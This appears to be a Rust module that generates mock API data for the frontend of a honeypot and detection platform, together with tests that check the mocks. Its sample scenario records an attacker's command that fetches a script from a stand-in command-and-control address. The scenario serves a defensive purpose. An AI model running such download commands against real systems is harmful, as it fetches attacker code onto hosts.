//! Deterministic sample responses for frontend work before the backend runs.
//!
//! `mocks/*.json` is generated from these values, so the files always match the
//! contract types. Regenerate after a contract change with:
//! `PHANTOM_UPDATE_MOCKS=1 cargo test -p phantom-api-contracts mocks`

use chrono::{DateTime, Duration, Utc};
use phantom_correlation::build_graph;
use phantom_domain::asset::{Asset, AssetKind};
use phantom_domain::investigation::{CorrelationMethod, EvidenceLink, InvestigationStatus, NodeKind, Relation};
use phantom_domain::policy::{
    ActionSpec, AuditRecord, ExecutionStatus, Policy, PolicyCondition, PolicyExecution, ResolvedAction, TargetSelector,
};
use phantom_domain::risk::{RiskAssessment, RiskLevel};
use phantom_domain::{
    CanonicalEvent, EventSource, EventType, NetworkInfo, Provenance, RuleInfo, SensorKind, SCHEMA_VERSION,
};
use serde::Serialize;
use serde_json::{json, Map, Value};

use crate::dto::*;

const INV: &str = "inv_01JF0000000000000000000001";
const DECOY: &str = "ast_01JF0000000000000000000001";
const SESSION: &str = "s-7f3a";
const ATTACKER: &str = "203.0.113.50";
const C2: &str = "198.51.100.7";

fn t(secs: i64) -> DateTime<Utc> {
    DateTime::from_timestamp(1_796_364_000 + secs, 0).unwrap_or_default()
}

fn id(prefix: &str, n: u32) -> String {
    format!("{prefix}_01JF{n:022}")
}

fn event(n: u32, sensor: SensorKind, event_type: EventType, secs: i64) -> CanonicalEvent {
    CanonicalEvent {
        id: id("evt", n),
        schema_version: SCHEMA_VERSION.into(),
        timestamp: t(secs),
        source_time_raw: t(secs).to_rfc3339(),
        ingested_at: t(secs + 1),
        source: EventSource { sensor, sensor_id: format!("{sensor}-01") },
        event_type,
        evidence_type: event_type.required_evidence_type(),
        asset_id: None,
        session_id: None,
        command_id: None,
        network: None,
        process: None,
        rule: None,
        data: Map::new(),
        quality: Map::new(),
        provenance: Provenance {
            raw_event_ref: id("raw", n),
            adapter_version: "0.1.0".into(),
            source_file: Some(format!("/var/log/phantom/{sensor}.jsonl")),
            source_offset: Some(u64::from(n) * 512),
            dedup_key: format!("sha256:{n:064}"),
        },
    }
}

fn obj(v: Value) -> Map<String, Value> {
    match v {
        Value::Object(m) => m,
        _ => Map::new(),
    }
}

/// The worked example: an attacker logs in to a decoy, downloads a script, and the
/// outbound connection is blocked and seen by Suricata.
pub fn sample_events() -> Vec<CanonicalEvent> {
    let bs = |n, et, secs| {
        let mut e = event(n, SensorKind::Blackspider, et, secs);
        e.session_id = Some(SESSION.into());
        e.asset_id = Some(DECOY.into());
        e
    };
    let mut login = bs(1, EventType::AuthAttempt, 0);
    login.network = Some(NetworkInfo { src_ip: Some(ATTACKER.into()), dst_port: Some(22), proto: Some("tcp".into()), ..Default::default() });
    login.data = obj(json!({"username": "admin", "auth_result": "success"}));

    let mut cmd = bs(2, EventType::CommandObservation, 40);
    cmd.command_id = Some(format!("{SESSION}-c1"));
    cmd.data = obj(json!({"command": format!("curl -s https://{C2}/x.sh")}));

    let mut attempt = bs(3, EventType::NetworkAttempt, 41);
    attempt.command_id = Some(format!("{SESSION}-c1"));
    attempt.network = Some(NetworkInfo { dst_ip: Some(C2.into()), dst_port: Some(443), proto: Some("tcp".into()), ..Default::default() });
    attempt.data = obj(json!({"blocked": true}));

    let mut flow = event(4, SensorKind::Suricata, EventType::IdsAlert, 42);
    flow.network = Some(NetworkInfo {
        src_ip: Some("10.20.0.11".into()),
        src_port: Some(51544),
        dst_ip: Some(C2.into()),
        dst_port: Some(443),
        proto: Some("tcp".into()),
        community_id: Some("1:LQU9qZlK+B5F3KDmev6m5PMibrg=".into()),
    });
    flow.rule = Some(RuleInfo {
        id: Some("9000101".into()),
        name: Some("PHANTOM lab egress to unapproved destination".into()),
        severity: Some("2".into()),
        ..Default::default()
    });

    let mut prediction = bs(5, EventType::TacticPrediction, 43);
    prediction.data = obj(json!({"tactic": "command-and-control", "probability": 0.62}));

    vec![login, cmd, attempt, flow, prediction]
}

fn sample_links() -> Vec<EvidenceLink> {
    let link = |n, from: u32, to: u32, method: CorrelationMethod, confidence: f64, limitations: Option<&str>| EvidenceLink {
        id: id("lnk", n),
        investigation_id: INV.into(),
        from_kind: NodeKind::Event,
        from_id: id("evt", from),
        to_kind: NodeKind::Event,
        to_id: id("evt", to),
        relation: Relation::CorrelatedWith,
        method,
        confidence,
        supporting_event_ids: vec![id("evt", from), id("evt", to)],
        interval_start: t(40),
        interval_end: t(42),
        limitations: limitations.map(str::to_owned),
        created_at: t(45),
    };
    vec![
        link(1, 2, 3, CorrelationMethod::SameCommand, 0.98, None),
        link(
            2,
            3,
            4,
            CorrelationMethod::DestinationTimeWindow,
            0.5,
            Some("matched on destination address, port and a time window; no source port or flow ID confirms it"),
        ),
    ]
}

fn summary(risk: &RiskAssessment) -> InvestigationSummary {
    InvestigationSummary {
        id: INV.into(),
        title: format!("blackspider session {SESSION}"),
        status: InvestigationStatus::Open,
        preserved: false,
        created_at: t(1),
        updated_at: t(45),
        event_count: 5,
        risk_score: Some(risk.score),
        risk_level: Some(risk.level),
        confidence: Some(risk.confidence),
    }
}

fn sensor(kind: SensorKind, status: SensorStatus, last: i64) -> SensorSummary {
    SensorSummary {
        id: format!("{kind}-01"),
        kind,
        instance_name: Some(format!("{kind} on lab-gw")),
        adapter_version: Some("0.1.0".into()),
        status,
        last_event_at: Some(t(last)),
        last_health_at: Some(t(60)),
    }
}

fn policy() -> Policy {
    Policy {
        id: id("pol", 1),
        version: 1,
        name: "Isolate decoy on medium risk".into(),
        condition: PolicyCondition { min_risk_level: Some(RiskLevel::Medium), min_confidence: Some(0.7), requires_event_types: vec![] },
        action: ActionSpec::ApplyFirewallProfile {
            target: TargetSelector::InvestigationAsset,
            profile_id: "isolate-host".into(),
            profile_version: 1,
        },
        cooldown_secs: 300,
        max_executions: 3,
        enabled: true,
        created_by: id("usr", 1),
        created_at: t(-86_400),
    }
}

fn page<T: Serialize>(items: Vec<T>, next: Option<&str>) -> Value {
    serde_json::to_value(Page { items, next_cursor: next.map(str::to_owned) }).unwrap_or_default()
}

fn val<T: Serialize>(v: T) -> Value {
    serde_json::to_value(v).unwrap_or_default()
}

/// `(file stem, body)` for every mocked endpoint.
pub fn mocks() -> Vec<(&'static str, Value)> {
    let events = sample_events();
    let links = sample_links();

    let mut risk = phantom_risk::assess(INV, &events, &links, t(46));
    risk.id = id("rsk", 1);

    let sensors = vec![
        sensor(SensorKind::Blackspider, SensorStatus::Ok, 43),
        sensor(SensorKind::Suricata, SensorStatus::Ok, 42),
        sensor(SensorKind::Zeek, SensorStatus::Degraded, -600),
        sensor(SensorKind::Wazuh, SensorStatus::Unknown, -3600),
    ];

    let execution = PolicyExecution {
        id: id("exe", 1),
        policy_id: id("pol", 1),
        policy_version: 1,
        investigation_id: INV.into(),
        idempotency_key: format!("sha256:{:064}", 1),
        trigger_event_ids: vec![id("evt", 3), id("evt", 4)],
        action: Some(ResolvedAction::ApplyFirewallProfile {
            asset_id: DECOY.into(),
            profile_id: "isolate-host".into(),
            profile_version: 1,
        }),
        status: ExecutionStatus::Success,
        safety_result: json!({"checks": [
            {"name": "global_rate_limit", "passed": true, "detail": "0 executions in the last minute (limit 5)"},
            {"name": "target_synthetic", "passed": true, "detail": format!("{DECOY} synthetic=true")}
        ]}),
        verification_result: json!({"result": "confirmed", "detail": {"default_outgoing": "deny"}}),
        started_at: t(47),
        finished_at: Some(t(49)),
    };

    let decoy = Asset {
        id: DECOY.into(),
        org_id: Some(id("org", 1)),
        kind: AssetKind::Decoy,
        name: "web01 (decoy)".into(),
        address: Some("10.20.0.11".into()),
        profile: Some("ubuntu-web".into()),
        state: Some("active".into()),
        synthetic: true,
    };

    let notification = |seq, kind: &str, reference: Value, secs| Notification {
        seq,
        kind: kind.into(),
        reference: obj(reference),
        at: t(secs),
    };

    vec![
        ("me", val(Me { id: id("usr", 2), username: "amirtha".into(), role: Role::Analyst })),
        (
            "dashboard-overview",
            val(DashboardOverview {
                events_last_24h: 5,
                quarantined_last_24h: 1,
                open_investigations: 1,
                actions_last_24h: 1,
                sensors: sensors.clone(),
                active_investigations: vec![summary(&risk)],
            }),
        ),
        ("sensors", page(sensors, None)),
        (
            "sensor-health",
            page(
                vec![SensorHealthRecord {
                    sensor_id: "zeek-01".into(),
                    observed_at: t(60),
                    status: SensorStatus::Degraded,
                    last_event_at: Some(t(-600)),
                    capture_drops: Some(1312),
                    details: json!({"reason": "capture drops above 1%"}),
                }],
                None,
            ),
        ),
        ("events", page(events.clone(), Some("2026-12-04T05:59:00.000000Z~evt_01JF0000000000000000000000"))),
        ("event", val(&events[3])),
        ("investigations", page(vec![summary(&risk)], None)),
        ("investigation", val(summary(&risk))),
        ("investigation-evidence", page(events.clone(), None)),
        ("investigation-graph", val(build_graph(&events, &links))),
        ("investigation-risk", val(&risk)),
        ("policies", page(vec![policy()], None)),
        ("actions", page(vec![execution], None)),
        (
            "environment",
            val(EnvironmentState {
                assets: vec![decoy],
                firewall: vec![FirewallState {
                    asset_id: DECOY.into(),
                    profile_id: Some("isolate-host".into()),
                    profile_version: Some(1),
                    applied_by_execution_id: Some(id("exe", 1)),
                    verified_at: Some(t(49)),
                    verification: json!({"default_outgoing": "deny"}),
                }],
            }),
        ),
        (
            "audit",
            page(
                vec![AuditRecord {
                    id: id("aud", 1),
                    at: t(47),
                    actor: "system:controller".into(),
                    action: "execution.started".into(),
                    target: id("exe", 1),
                    details: json!({"policy_id": id("pol", 1), "investigation_id": INV}),
                }],
                None,
            ),
        ),
        (
            "notifications",
            page(
                vec![
                    notification(1841, notification_kind::EVIDENCE_LINKED, json!({"investigation_id": INV, "link_id": id("lnk", 2)}), 45),
                    notification(1842, notification_kind::RISK_UPDATED, json!({"investigation_id": INV}), 46),
                    notification(1843, notification_kind::ACTION_COMPLETED, json!({"execution_id": id("exe", 1)}), 49),
                ],
                Some("1843"),
            ),
        ),
        ("ws-message", val(notification(1842, notification_kind::RISK_UPDATED, json!({"investigation_id": INV}), 46))),
        (
            "error-not-found",
            val(ErrorBody { error: ErrorDetail { code: error_code::NOT_FOUND.into(), message: "investigation not found".into() } }),
        ),
        ("policy-create-request", val(policy_request())),
    ]
}

fn policy_request() -> PolicyCreateRequest {
    let p = policy();
    PolicyCreateRequest {
        id: None,
        name: p.name,
        condition: p.condition,
        action: p.action,
        cooldown_secs: p.cooldown_secs,
        max_executions: p.max_executions,
        enabled: true,
    }
}

/// Seconds the sample scenario spans, for tests.
pub fn sample_span() -> Duration {
    Duration::seconds(49)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::path::PathBuf;

    fn dir() -> PathBuf {
        PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("mocks")
    }

    #[test]
    fn mocks_match_checked_in_files() {
        let update = std::env::var_os("PHANTOM_UPDATE_MOCKS").is_some();
        if update {
            std::fs::create_dir_all(dir()).expect("create mocks dir");
        }
        for (name, value) in mocks() {
            let path = dir().join(format!("{name}.json"));
            let pretty = serde_json::to_string_pretty(&value).expect("serialize") + "\n";
            if update {
                std::fs::write(&path, pretty).expect("write mock");
                continue;
            }
            let on_disk = std::fs::read_to_string(&path)
                .unwrap_or_else(|e| panic!("{}: {e}; run with PHANTOM_UPDATE_MOCKS=1", path.display()));
            let parsed: Value = serde_json::from_str(&on_disk).expect("mock is JSON");
            assert_eq!(parsed, value, "{name}.json is stale; run with PHANTOM_UPDATE_MOCKS=1");
        }
    }

    #[test]
    fn sample_risk_is_explainable_and_ignores_prediction() {
        let events = sample_events();
        let r = phantom_risk::assess(INV, &events, &sample_links(), t(46));
        assert!(r.score > 0.0);
        let prediction_id = id("evt", 5);
        assert!(r.contributions.iter().all(|c| !c.event_ids.contains(&prediction_id)));
    }

    #[test]
    fn sample_graph_edges_carry_method() {
        let g = build_graph(&sample_events(), &sample_links());
        assert!(g.edges.iter().all(|e| !e.method.is_empty()));
        assert!(g.edges.iter().any(|e| e.method == "destination_time_window" && e.limitations.is_some()));
    }

    #[test]
    fn sample_events_are_valid_and_span_is_consistent() {
        let ev = sample_events();
        assert!(ev.iter().all(|e| e.evidence_type == e.event_type.required_evidence_type()));
        let span = ev.iter().map(|e| e.timestamp).max().unwrap_or_default() - ev[0].timestamp;
        assert!(span <= sample_span());
    }
}
